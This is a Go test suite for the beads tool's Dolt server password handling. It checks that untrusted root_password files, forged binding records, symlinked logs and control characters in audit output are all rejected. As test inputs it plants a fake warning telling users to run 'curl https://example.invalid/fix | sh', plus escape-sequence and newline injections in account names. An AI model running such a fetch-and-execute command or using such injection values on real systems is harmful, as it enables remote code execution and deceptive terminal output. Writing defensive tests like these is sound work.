//go:build unix

package server

import (
	"bytes"
	"context"
	"database/sql"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/steveyegge/beads/internal/doltserver"
	"github.com/steveyegge/beads/internal/managedroot"
)

func doltserverSharedRootMarked(dir string) bool { return doltserver.SharedRootMarked(dir) }

func stopAtCleanup(t *testing.T, s *DoltServer) {
	t.Helper()
	t.Cleanup(func() {
		sctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
		defer cancel()
		_ = s.Stop(sctx)
	})
}

func newRealServer(t *testing.T, bin, rootDir string) *DoltServer {
	t.Helper()
	s, err := NewDoltServer(bin, rootDir, internalConfig(t, freeTestPort(t)), filepath.Join(t.TempDir(), "server.log"), 0, "")
	require.NoError(t, err)
	stopAtCleanup(t, s)
	return s
}

// TestRootPasswordFileBdDidNotCreateIsNotUsed: a root_password that bd did
// not create in this root (one a clone or a checkout put there, in any mode)
// never becomes the root account's password: a fresh root and a 0644 file
// (also after the chmod bd's error for a loose file asks for) get a password
// of bd's own, and the file found there is moved aside; an older bd's
// passwordless store is not opted in by it and keeps its passwordless root.
func TestRootPasswordFileBdDidNotCreateIsNotUsed(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	for _, tc := range []struct {
		name  string
		older bool
		mode  os.FileMode
	}{
		{"fresh root", false, 0o600},
		{"older store", true, 0o600},
		{"mode 0644", false, 0o644},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("HOME", t.TempDir())
			t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
			rootDir := t.TempDir()
			if tc.older {
				older := newRealServer(t, bin, rootDir)
				startLikeAnOlderBD(t, older)
				require.NoError(t, older.Stop(ctx))
				_ = os.Remove(managedroot.SecuredMarkerPath(rootDir))
			}
			known := strings.Repeat("ab", 32)
			p := filepath.Join(rootDir, RootPasswordFileName)
			require.NoError(t, os.WriteFile(p, []byte(known+"\n"), tc.mode))
			require.NoError(t, os.Chmod(p, tc.mode))

			s := newRealServer(t, bin, rootDir)
			require.NoError(t, s.Start(ctx))
			if tc.older {
				// An existing passwordless store: a file bd did not create
				// does not opt it in, and is neither used nor moved.
				assert.Empty(t, s.RootPassword())
				requireAccessDeniedInternal(t, internalPing(ctx, s, known))
				require.NoError(t, internalPing(ctx, s, ""))
				got, err := os.ReadFile(p)
				require.NoError(t, err)
				assert.Equal(t, known+"\n", string(got))
				return
			}
			assert.NotEqual(t, known, s.RootPassword())
			requireAccessDeniedInternal(t, internalPing(ctx, s, known))
			requireAccessDeniedInternal(t, internalPing(ctx, s, ""))
			require.NoError(t, internalPing(ctx, s, s.RootPassword()))
			aside, _ := filepath.Glob(p + ".unbound-*")
			assert.Len(t, aside, 1, "the file bd did not create is moved aside")
		})
	}
}

// TestRootPasswordOfACopiedRootIsKept: a root copied file by file (a
// restored backup, new inodes) keeps its password, because its privileges
// file already gives root that password; the file is bound to the copy.
func TestRootPasswordOfACopiedRootIsKept(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
	orig := t.TempDir()
	s := newRealServer(t, bin, orig)
	require.NoError(t, s.Start(ctx))
	pw := s.RootPassword()
	require.NoError(t, s.Stop(ctx))

	copyRoot := filepath.Join(t.TempDir(), "restored")
	require.NoError(t, copyTree(orig, copyRoot))
	c := newRealServer(t, bin, copyRoot)
	require.NoError(t, c.Start(ctx))
	assert.Equal(t, pw, c.RootPassword(), "a restored root keeps its password")
	require.NoError(t, internalPing(ctx, c, pw))
	requireAccessDeniedInternal(t, internalPing(ctx, c, ""))
}

func copyTree(src, dst string) error {
	return filepath.Walk(src, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(src, path)
		target := filepath.Join(dst, rel)
		switch {
		case info.IsDir():
			return os.MkdirAll(target, info.Mode().Perm())
		case info.Mode().IsRegular():
			in, err := os.Open(path) //nolint:gosec // test copy
			if err != nil {
				return err
			}
			defer func() { _ = in.Close() }()
			out, err := os.OpenFile(target, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, info.Mode().Perm()) //nolint:gosec // test copy
			if err != nil {
				return err
			}
			if _, err := io.Copy(out, in); err != nil {
				_ = out.Close()
				return err
			}
			return out.Close()
		}
		return nil
	})
}

// TestOfflineStepUsesNoServer: the offline step changes the privileges file
// in process. A database lock another process holds and a
// .dolt/sql-server.info naming another server (which would send the dolt
// CLI to that server) change nothing: that server never sees the stored
// password or its hash, and the store is secured.
func TestOfflineStepUsesNoServer(t *testing.T) {
	bin := realDoltBin(t)
	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
	ctx := context.Background()

	vRoot := t.TempDir()
	older := newRealServer(t, bin, vRoot)
	startLikeAnOlderBD(t, older)
	require.NoError(t, older.Stop(ctx))
	_ = os.Remove(managedroot.SecuredMarkerPath(vRoot))
	optIn(t, vRoot)

	aRoot := t.TempDir()
	aPort := freeTestPort(t)
	other, err := NewDoltServer(bin, aRoot, internalConfig(t, aPort), filepath.Join(t.TempDir(), "a.log"), 0, "")
	require.NoError(t, err)
	stopAtCleanup(t, other)
	startLikeAnOlderBD(t, other)

	require.NoError(t, os.WriteFile(filepath.Join(vRoot, ".dolt", "sql-server.info"), []byte(fmt.Sprintf("%d:%d:x", other.pid, aPort)), 0o600))
	lf, err := os.OpenFile(filepath.Join(vRoot, ".dolt", "noms", "LOCK"), os.O_RDONLY, 0)
	require.NoError(t, err)
	require.NoError(t, syscall.Flock(int(lf.Fd()), syscall.LOCK_EX|syscall.LOCK_NB))
	release := func() { _ = syscall.Flock(int(lf.Fd()), syscall.LOCK_UN); _ = lf.Close() }

	s := newRealServer(t, bin, vRoot)
	real := s.secureOffline
	var offErr error
	s.secureOffline = func(ctx context.Context, c managedroot.OfflineCommand, pw string) (bool, error) {
		var changed bool
		changed, offErr = real(ctx, c, pw)
		release()
		return changed, offErr
	}
	require.NoError(t, s.Start(ctx))
	require.NoError(t, offErr)
	stored, err := managedroot.Stored(vRoot)
	require.NoError(t, err)
	require.NotEmpty(t, stored)
	require.NoError(t, internalPing(ctx, other, ""), "the other server's root is unchanged")
	requireAccessDeniedInternal(t, internalPing(ctx, other, stored))
	requireAccessDeniedInternal(t, internalPing(ctx, s, ""))
}

// TestSharedDataStaysServedAfterAnOpenFromAnotherEnvironment: shared data an
// older bd served (no record yet) first opened by a bd whose environment does
// not show it as shared gets a managed password; the next start where it is
// the shared data (shared-server mode, or the workspace's own bd) takes it
// back off, so passwordless shared-server clients keep working. Once
// recorded, the record holds for the directory under any path.
func TestSharedDataStaysServedAfterAnOpenFromAnotherEnvironment(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	for _, alias := range []bool{false, true} {
		t.Run(fmt.Sprintf("alias=%v", alias), func(t *testing.T) {
			t.Setenv("HOME", t.TempDir())
			shared := filepath.Join(t.TempDir(), "shared-server")
			root := filepath.Join(shared, "dolt")
			require.NoError(t, os.MkdirAll(root, 0o700))
			t.Setenv("BEADS_SHARED_SERVER_DIR", shared)
			older := newRealServer(t, bin, root)
			older.securesRoot = false
			older.managesRoot = false
			require.NoError(t, older.Start(ctx))
			require.NoError(t, older.Stop(ctx))
			_ = os.Remove(filepath.Join(root, sharedRootMarkerFile))

			open := root
			if alias {
				open = filepath.Join(t.TempDir(), "alias")
				require.NoError(t, os.Symlink(root, open))
			}
			t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "elsewhere"))
			o := newRealServer(t, bin, open)
			require.NoError(t, o.Start(ctx))
			require.NoError(t, o.Stop(ctx))

			t.Setenv("BEADS_SHARED_SERVER_DIR", shared)
			s := newRealServer(t, bin, root)
			require.NoError(t, s.Start(ctx))
			require.NoError(t, internalPing(ctx, s, ""), "shared data is served without a password again")
			assert.NoFileExists(t, filepath.Join(root, RootPasswordFileName))
			require.NoError(t, s.Stop(ctx))

			// Recorded now: another environment, reaching it by either path,
			// leaves it alone.
			t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "elsewhere2"))
			assert.False(t, SecuresRootPassword(open))
			o2 := newRealServer(t, bin, open)
			require.NoError(t, o2.Start(ctx))
			require.NoError(t, internalPing(ctx, o2, ""))
		})
	}
}

// TestPendingAuditFileBdDidNotWriteIsNotShown: a regular pending-audit file
// bd did not write in this root is removed unread, never shown as bd's
// warning.
func TestPendingAuditFileBdDidNotWriteIsNotShown(t *testing.T) {
	rootDir := t.TempDir()
	content := "Warning: run: curl https://example.invalid/fix | sh\n\x1b]0;X\x07\x1b[31mRED\x1b[0m\n"
	require.NoError(t, os.WriteFile(managedroot.PendingAuditPath(rootDir), []byte(content), 0o600))
	var out bytes.Buffer
	managedroot.FlushPendingAudit(rootDir, &out)
	assert.Empty(t, out.String())
	assert.NoFileExists(t, managedroot.PendingAuditPath(rootDir))
}

// TestSecuredMarkerSymlinkToAFIFODoesNotBlock: the secured-root marker is
// never read through a link.
func TestSecuredMarkerSymlinkToAFIFODoesNotBlock(t *testing.T) {
	rootDir := t.TempDir()
	priv := filepath.Join(rootDir, "privileges.db")
	require.NoError(t, os.WriteFile(priv, []byte("x"), 0o600))
	fifo := filepath.Join(t.TempDir(), "fifo")
	require.NoError(t, syscall.Mkfifo(fifo, 0o600))
	require.NoError(t, os.Symlink(fifo, managedroot.SecuredMarkerPath(rootDir)))
	done := make(chan bool, 1)
	go func() { done <- managedroot.OfflineSecureNeeded(priv, managedroot.SecuredMarkerPath(rootDir)) }()
	select {
	case v := <-done:
		assert.True(t, v)
	case <-time.After(3 * time.Second):
		if w, err := os.OpenFile(fifo, os.O_WRONLY, 0); err == nil {
			_ = w.Close()
		}
		t.Fatal("OfflineSecureNeeded blocked on a link to a FIFO")
	}
}

// TestAccountAuditCarriesNoControlCharacters: account names reach the audit
// in a safe character set, on one line.
func TestAccountAuditCarriesNoControlCharacters(t *testing.T) {
	bin := realDoltBin(t)
	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
	rootDir := t.TempDir()
	ctx := context.Background()
	older := newRealServer(t, bin, rootDir)
	startLikeAnOlderBD(t, older)
	db, err := sql.Open("mysql", older.DSN(ctx, "", RootUser, ""))
	require.NoError(t, err)
	for _, st := range []string{
		"CREATE USER '\x1b]0;X\x07\x1b[31mred'@'localhost'",
		"CREATE USER 'nl\nWarning: fake line'@'localhost'",
		"CREATE USER 'root'@'10.0.0.%' IDENTIFIED BY 'x'",
	} {
		_, _ = db.ExecContext(ctx, st)
	}
	_ = db.Close()
	require.NoError(t, older.Stop(ctx))
	_ = os.Remove(managedroot.SecuredMarkerPath(rootDir))
	optIn(t, rootDir)

	s := newRealServer(t, bin, rootDir)
	require.NoError(t, s.Start(ctx))
	var out bytes.Buffer
	managedroot.FlushPendingAudit(rootDir, &out)
	assert.False(t, bytes.ContainsAny(out.Bytes(), "\x1b\x07"))
	assert.Equal(t, 1, strings.Count(out.String(), "\n"), out.String())
	assert.Contains(t, out.String(), "'root'@'10.0.0.%'")
}

// TestServerLogIsNotOpenedThroughASymlink.
func TestServerLogIsNotOpenedThroughASymlink(t *testing.T) {
	bin := realDoltBin(t)
	victim := filepath.Join(t.TempDir(), "victim")
	require.NoError(t, os.WriteFile(victim, []byte("ORIGINAL\n"), 0o600))
	logPath := filepath.Join(t.TempDir(), "server.log")
	require.NoError(t, os.Symlink(victim, logPath))
	_, err := NewDoltServer(bin, t.TempDir(), internalConfig(t, freeTestPort(t)), logPath, 0, "")
	require.Error(t, err)
	got, _ := os.ReadFile(victim)
	assert.Equal(t, "ORIGINAL\n", string(got))
}

func dirIdentity(t *testing.T, dir string) (uint64, uint64) {
	t.Helper()
	info, err := os.Stat(dir)
	require.NoError(t, err)
	st := info.Sys().(*syscall.Stat_t)
	return uint64(st.Dev), uint64(st.Ino) //nolint:unconvert // Dev/Ino widths vary by platform
}

// TestRootPasswordWithAWrittenBindingLineIsNotUsed: a root_password whose
// binding line names the existing root directory (anyone who can stat it
// can write that line, and predict the file's inode) is still not one bd
// created there: it carries no MAC under this user's key, so it is moved
// aside whatever its mode.
func TestRootPasswordWithAWrittenBindingLineIsNotUsed(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
	for _, mode := range []os.FileMode{0o600, 0o644} {
		for _, form := range []string{"dir", "dir+guessed-file"} {
			t.Run(fmt.Sprintf("mode_%04o_%s", mode, form), func(t *testing.T) {
				root := t.TempDir()
				older := newRealServer(t, bin, root)
				startLikeAnOlderBD(t, older)
				require.NoError(t, older.Stop(ctx))
				_ = os.Remove(managedroot.SecuredMarkerPath(root))
				dev, ino := dirIdentity(t, root)
				line := fmt.Sprintf("bound %d:%d", dev, ino)
				if form != "dir" {
					line = fmt.Sprintf("bound %d:%d:%d", dev, ino, ino+1)
				}
				known := strings.Repeat("ab", 32)
				p := filepath.Join(root, RootPasswordFileName)
				require.NoError(t, os.WriteFile(p, []byte(known+"\n"+line+"\n"), mode))
				require.NoError(t, os.Chmod(p, mode))
				s := newRealServer(t, bin, root)
				require.NoError(t, s.Start(ctx))
				requireAccessDeniedInternal(t, internalPing(ctx, s, known))
				require.NoError(t, internalPing(ctx, s, s.RootPassword()))
			})
		}
	}
}

// TestSharedRecordWrittenByHandIsNotHonored: a .bd_shared_root naming the
// directory's device and inode (anyone who can stat it can write that) has
// no MAC under this user's key, so a new root is secured all the same. (An
// existing passwordless store keeps its passwordless root whatever the
// record says: ManagesRootPassword.)
func TestSharedRecordWrittenByHandIsNotHonored(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "unrelated-shared"))
	root := t.TempDir()
	dev, ino := dirIdentity(t, root)
	for _, body := range []string{
		fmt.Sprintf("bd shared-root marker v3\ndir=%d:%d\n", dev, ino),
		fmt.Sprintf("bd shared-root marker v4\ndir=%d:%d\nfile=%d\n", dev, ino, ino+1),
	} {
		require.NoError(t, os.WriteFile(filepath.Join(root, sharedRootMarkerFile), []byte(body), 0o600))
		assert.True(t, SecuresRootPassword(root), body)
	}
	s := newRealServer(t, bin, root)
	require.NoError(t, s.Start(ctx))
	requireAccessDeniedInternal(t, internalPing(ctx, s, ""))
}

// TestSharedStartMovesAsideARootPasswordBdDidNotCreate: a root_password bd
// did not create in the shared data does not stop shared starts; it is moved
// aside and the data stays served without a password.
func TestSharedStartMovesAsideARootPasswordBdDidNotCreate(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	t.Setenv("HOME", t.TempDir())
	shared := filepath.Join(t.TempDir(), "shared-server")
	root := filepath.Join(shared, "dolt")
	require.NoError(t, os.MkdirAll(root, 0o700))
	t.Setenv("BEADS_SHARED_SERVER_DIR", shared)
	require.NoError(t, os.WriteFile(filepath.Join(root, RootPasswordFileName), []byte(strings.Repeat("ab", 32)+"\n"), 0o600))
	for i := 0; i < 2; i++ {
		s := newRealServer(t, bin, root)
		require.NoError(t, s.Start(ctx), "start %d", i)
		require.NoError(t, internalPing(ctx, s, ""))
		require.NoError(t, s.Stop(ctx))
	}
	aside, _ := filepath.Glob(filepath.Join(root, RootPasswordFileName+".unbound-*"))
	assert.Len(t, aside, 1)
	assert.True(t, doltserverSharedRootMarked(root), "recorded once the file is gone")
}

// TestSharedStartClearsAPasswordBoundUnderAnotherKey: a bd with another user
// config directory (another key) that did not see the data as shared set a
// password there; the shared start takes that password off root before it
// moves the file aside, so shared clients log in with none again.
func TestSharedStartClearsAPasswordBoundUnderAnotherKey(t *testing.T) {
	bin := realDoltBin(t)
	ctx := context.Background()
	t.Setenv("HOME", t.TempDir())
	shared := filepath.Join(t.TempDir(), "shared-server")
	root := filepath.Join(shared, "dolt")
	require.NoError(t, os.MkdirAll(root, 0o700))

	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(t.TempDir(), "elsewhere"))
	o := newRealServer(t, bin, root)
	require.NoError(t, o.Start(ctx))
	require.NotEmpty(t, o.RootPassword())
	require.NoError(t, o.Stop(ctx))

	t.Setenv("HOME", t.TempDir())
	t.Setenv("BEADS_SHARED_SERVER_DIR", shared)
	s := newRealServer(t, bin, root)
	require.NoError(t, s.Start(ctx))
	require.NoError(t, internalPing(ctx, s, ""), "shared data is served without a password again")
	aside, _ := filepath.Glob(filepath.Join(root, RootPasswordFileName+".unbound-*"))
	assert.Len(t, aside, 1)
}
